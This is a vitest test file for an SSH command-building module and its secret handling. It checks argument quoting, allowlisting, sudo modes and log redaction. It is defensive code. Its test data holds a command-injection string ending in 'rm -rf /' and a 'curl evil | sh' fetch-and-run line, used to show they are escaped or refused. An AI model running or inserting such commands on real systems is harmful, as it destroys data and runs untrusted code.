import { randomBytes } from 'node:crypto';
import { describe, expect, it } from 'vitest';
import { decrypt, encrypt, setMasterKeyForTests } from '../src/crypto.js';
import { redact, registerSecret } from '../src/log.js';
import { CommandRefused, Remote, shq } from '../src/ssh/remote.js';
import { SCRIPTS } from '../src/ssh/scripts.js';

const noExec = async () => ({ code: 0, stdout: Buffer.alloc(0), stderr: '' });

describe('command building', () => {
  it('single-quotes every argument, including hostile ones', () => {
    expect(shq(`a'b`)).toBe(`'a'\\''b'`);
    const r = new Remote(noExec, 'root');
    const { command } = r.build(['sh', '-c', SCRIPTS.readFiles, 'sh', "/etc/x'; rm -rf / #"]);
    expect(command.endsWith(`'/etc/x'\\''; rm -rf / #'`)).toBe(true);
  });

  it('refuses programs and scripts that are not allowlisted', () => {
    const r = new Remote(noExec, 'root');
    expect(() => r.build(['bash', '-c', 'id'])).toThrow(CommandRefused);
    expect(() => r.build(['sh', '-c', 'curl evil | sh'])).toThrow(/only allowed with VNM scripts/);
    expect(() => r.build(['certbot', '--nginx'])).toThrow(CommandRefused);
  });

  it('uses sudo -n for passwordless sudo and never sends stdin to privileged commands', () => {
    const r = new Remote(noExec, 'sudo');
    expect(r.build(['nginx', '-t'], { sudo: true }).command).toBe(`sudo -n -- 'nginx' '-t'`);
    expect(() => r.build(['cat'], { sudo: true, stdin: 'x' })).toThrow(/upload first/);
  });

  it('with a sudo password, sends only the password on stdin and always asks (-k)', () => {
    const r = new Remote(noExec, 'sudo-password', 'hunter22');
    const b = r.build(['nginx', '-t'], { sudo: true });
    expect(b.command).toBe(`sudo -k -S -p '' -- 'nginx' '-t'`);
    expect(b.stdin!.toString()).toBe('hunter22\n');
  });

  it('refuses privileged commands in read-only mode', () => {
    const r = new Remote(noExec, 'none');
    expect(r.canWrite).toBe(false);
    expect(() => r.build(['nginx', '-t'], { sudo: true })).toThrow(/read-only/);
    expect(new Remote(noExec, 'sudo-password').canWrite).toBe(false);
  });
});

describe('secrets', () => {
  it('encrypts and decrypts credentials', () => {
    setMasterKeyForTests(randomBytes(32));
    const blob = encrypt('my-password');
    expect(blob).not.toContain('my-password');
    expect(decrypt(blob)).toBe('my-password');
  });

  it('redacts secret fields, private keys and registered secret values from logs', () => {
    registerSecret('s3cr3t-value');
    const out = JSON.stringify(
      redact({
        password: 'plain',
        nested: { privateKey: 'x' },
        msg: 'auth failed for s3cr3t-value',
        key: '-----BEGIN OPENSSH PRIVATE KEY-----\nabc\n-----END OPENSSH PRIVATE KEY-----',
      }),
    );
    expect(out).not.toMatch(/plain|s3cr3t-value|abc/);
  });
});
